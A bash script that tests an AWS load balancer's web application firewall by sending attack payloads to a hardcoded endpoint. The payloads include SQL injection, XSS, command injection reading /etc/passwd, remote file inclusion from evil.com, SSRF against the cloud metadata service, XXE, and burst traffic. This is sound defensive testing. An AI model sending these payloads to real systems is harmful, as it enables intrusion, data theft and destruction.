```bash

#!/bin/bash

# ALB WAF Attack Testing Script
# This script simulates various attack types to test WAF protection
# Use this against your test/staging environment only

set -e

# Configuration
ALB_ENDPOINT="bot-bait-1949589783.us-east-1.elb.amazonaws.com"  # Replace with your ALB endpoint
TEST_ENDPOINT="/"  # Replace with your test endpoint

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Logging functions
log() {
    echo -e "${BLUE}[$(date '+%Y-%m-%d %H:%M:%S')]${NC} $1"
}

success() {
    echo -e "${GREEN}✅ $1${NC}"
}

warning() {
    echo -e "${YELLOW}⚠️ $1${NC}"
}

error() {
    echo -e "${RED}❌ $1${NC}"
}

# Test function
test_request() {
    local test_name="$1"
    local payload="$2"
    local method="${3:-GET}"
    local content_type="${4:-application/x-www-form-urlencoded}"
    local expected_block="${5:-true}"
    
    log "Testing: $test_name"
    
    if [ "$method" = "POST" ]; then
        response=$(curl -s -w "HTTPSTATUS:%{http_code}" \
            -X POST \
            -H "Content-Type: $content_type" \
            -H "User-Agent: Mozilla/5.0 (compatible; TestBot/1.0)" \
            -d "$payload" \
            --connect-timeout 10 \
            --max-time 30 \
            "$ALB_ENDPOINT$TEST_ENDPOINT" 2>/dev/null || echo "HTTPSTATUS:000")
    else
        response=$(curl -s -w "HTTPSTATUS:%{http_code}" \
            -H "User-Agent: Mozilla/5.0 (compatible; TestBot/1.0)" \
            --connect-timeout 10 \
            --max-time 30 \
            "$ALB_ENDPOINT$TEST_ENDPOINT?$payload" 2>/dev/null || echo "HTTPSTATUS:000")
    fi
    
    http_code=$(echo "$response" | tr -d '
' | sed -e 's/.*HTTPSTATUS://')
    body=$(echo "$response" | sed -e 's/HTTPSTATUS:.*//g')
    
    if [ "$expected_block" = "true" ]; then
        if [ "$http_code" = "403" ] || [ "$http_code" = "406" ] || [ "$http_code" = "429" ]; then
            success "$test_name: Blocked (HTTP $http_code) ✓"
        else
            warning "$test_name: Not blocked (HTTP $http_code) - WAF may need tuning"
        fi
    else
        if [ "$http_code" = "200" ] || [ "$http_code" = "404" ]; then
            success "$test_name: Allowed (HTTP $http_code) ✓"
        else
            error "$test_name: Unexpected response (HTTP $http_code)"
        fi
    fi
    
    echo "---"
    sleep 1
}

# Rate limiting test
test_rate_limit() {
    local test_name="$1"
    local requests="$2"
    local delay="$3"
    
    log "Testing: $test_name (sending $requests requests with ${delay}s delay)"
    
    local blocked_count=0
    local allowed_count=0
    
    for i in $(seq 1 $requests); do
        response=$(curl -s -w "HTTPSTATUS:%{http_code}" \
            -H "User-Agent: Mozilla/5.0 (compatible; TestBot/1.0)" \
            --connect-timeout 5 \
            --max-time 10 \
            "$ALB_ENDPOINT$TEST_ENDPOINT?test=rate_limit_$i" 2>/dev/null || echo "HTTPSTATUS:000")
        
        http_code=$(echo "$response" | tr -d '
' | sed -e 's/.*HTTPSTATUS://')
        
        if [ "$http_code" = "403" ] || [ "$http_code" = "429" ]; then
            ((blocked_count++))
        elif [ "$http_code" = "200" ] || [ "$http_code" = "404" ]; then
            ((allowed_count++))
        fi
        
        echo -n "."
        sleep $delay
    done
    
    echo ""
    if [ $blocked_count -gt 0 ]; then
        success "$test_name: Rate limiting working! Blocked $blocked_count/$requests requests"
    else
        warning "$test_name: No rate limiting detected - all $allowed_count requests allowed"
    fi
    echo "---"
}

echo "=========================================="
echo "🛡️ ALB WAF Attack Testing Script"
echo "=========================================="
echo "Target: $ALB_ENDPOINT$TEST_ENDPOINT"
echo "Timestamp: $(date)"
echo "=========================================="

warning "⚠️ IMPORTANT: Only run this against test/staging environments!"
warning "⚠️ This script simulates real attacks and may trigger security alerts"
echo ""

# Test 1: Basic legitimate request (should be allowed)
test_request "Legitimate Request" "q=hello+world" "GET" "application/x-www-form-urlencoded" "false"

# Test 2: SQL Injection attacks
test_request "SQL Injection - Union Select" "id=1' UNION SELECT * FROM users--" "GET"
test_request "SQL Injection - Drop Table" "id=1'; DROP TABLE users; --" "GET"
test_request "SQL Injection - Boolean Based" "id=1' AND 1=1--" "GET"
test_request "SQL Injection - Time Based" "id=1'; WAITFOR DELAY '00:00:05'--" "GET"
test_request "SQL Injection - Error Based" "id=1' AND (SELECT COUNT(*) FROM information_schema.tables)>0--" "GET"

# Test 3: Cross-Site Scripting (XSS) attacks
test_request "XSS - Basic Script" "input=<script>alert('xss')</script>" "GET"
test_request "XSS - Event Handler" "input=<img src=x onerror=alert('xss')>" "GET"
test_request "XSS - JavaScript URL" "input=<a href=\"javascript:alert('xss')\">click</a>" "GET"
test_request "XSS - Encoded Script" "input=%3Cscript%3Ealert('xss')%3C/script%3E" "GET"
test_request "XSS - SVG Vector" "input=<svg onload=alert('xss')>" "GET"

# Test 4: Path Traversal attacks
test_request "Path Traversal - Basic" "file=../../../etc/passwd" "GET"
test_request "Path Traversal - Windows" "file=..\\..\\..\\windows\\system32\\drivers\\etc\\hosts" "GET"
test_request "Path Traversal - Encoded" "file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd" "GET"
test_request "Path Traversal - Double Encoded" "file=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd" "GET"

# Test 5: Command Injection attacks
test_request "Command Injection - Semicolon" "cmd=ls; cat /etc/passwd" "GET"
test_request "Command Injection - Pipe" "cmd=ls | cat /etc/passwd" "GET"
test_request "Command Injection - Backticks" "cmd=\`cat /etc/passwd\`" "GET"
test_request "Command Injection - Dollar" "cmd=\$(cat /etc/passwd)" "GET"

# Test 6: Local File Inclusion (LFI)
test_request "LFI - /etc/passwd" "page=/etc/passwd" "GET"
test_request "LFI - Windows Boot.ini" "page=C:\\boot.ini" "GET"
test_request "LFI - PHP Wrapper" "page=php://filter/read=convert.base64-encode/resource=/etc/passwd" "GET"

# Test 7: Remote File Inclusion (RFI)
test_request "RFI - External URL" "page=evil.com/shell.php" "GET"
test_request "RFI - FTP Protocol" "page=ftp://evil.com/shell.php" "GET"

# Test 8: Server-Side Request Forgery (SSRF)
test_request "SSRF - Localhost" "url=http://localhost:22" "GET"
test_request "SSRF - Internal IP" "url=192.168.1.1" "GET"
test_request "SSRF - Metadata Service" "url=169.254.169.254/latest/meta-data/" "GET"

# Test 9: XML External Entity (XXE)
xxe_payload='<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'
test_request "XXE Attack" "$xxe_payload" "POST" "application/xml"

# Test 10: LDAP Injection
test_request "LDAP Injection" "username=admin)(&(password=*))" "GET"
test_request "LDAP Injection - Bypass" "username=*)(uid=*))(|(uid=*" "GET"

# Test 11: NoSQL Injection
test_request "NoSQL Injection - MongoDB" "username[\$ne]=null&password[\$ne]=null" "POST" "application/x-www-form-urlencoded"

# Test 12: HTTP Header Injection
test_request "Header Injection" "redirect=evil.com%0d%0aSet-Cookie:%20admin=true" "GET"

# Test 13: Malicious User Agents
curl -s -w "HTTPSTATUS:%{http_code}" \
    -H "User-Agent: sqlmap/1.0 (sqlmap.org)" \
    "$ALB_ENDPOINT$TEST_ENDPOINT" > /dev/null
log "Testing: Malicious User Agent (sqlmap)"
echo "---"

curl -s -w "HTTPSTATUS:%{http_code}" \
    -H "User-Agent: Nikto/2.1.6" \
    "$ALB_ENDPOINT$TEST_ENDPOINT" > /dev/null
log "Testing: Scanner User Agent (Nikto)"
echo "---"

# Test 14: Large payload (potential DoS)
large_payload=$(printf 'A%.0s' {1..10000})
test_request "Large Payload DoS" "data=$large_payload" "POST"

# Test 15: Rate limiting test
echo "=========================================="
log "Starting Rate Limiting Tests"
echo "=========================================="

test_rate_limit "Rate Limiting - Fast Requests" 20 0.1
test_rate_limit "Rate Limiting - Burst Test" 50 0.05

echo "=========================================="
log "WAF Testing Complete!"
echo "=========================================="

echo "📊 Test Summary:"
echo "- Legitimate requests should return HTTP 200/404"
echo "- Attack attempts should return HTTP 403/406/429"
echo "- Rate limits should trigger after threshold"
echo ""
echo "🔍 To monitor activity:"
echo "1. Check CloudWatch Metrics: AWS/WAFV2 for security blocks"
echo "2. Check WAF Console: Sampled requests for blocked traffic"
echo "3. Check ALB access logs for detailed request information"
echo ""
echo "⚠️ Note: Some attacks may not be blocked if WAF rules need tuning"
echo "Consider enabling AWS Managed Rule Groups for better protection"

``` Note: Please be mindful when interacting with displayed links.
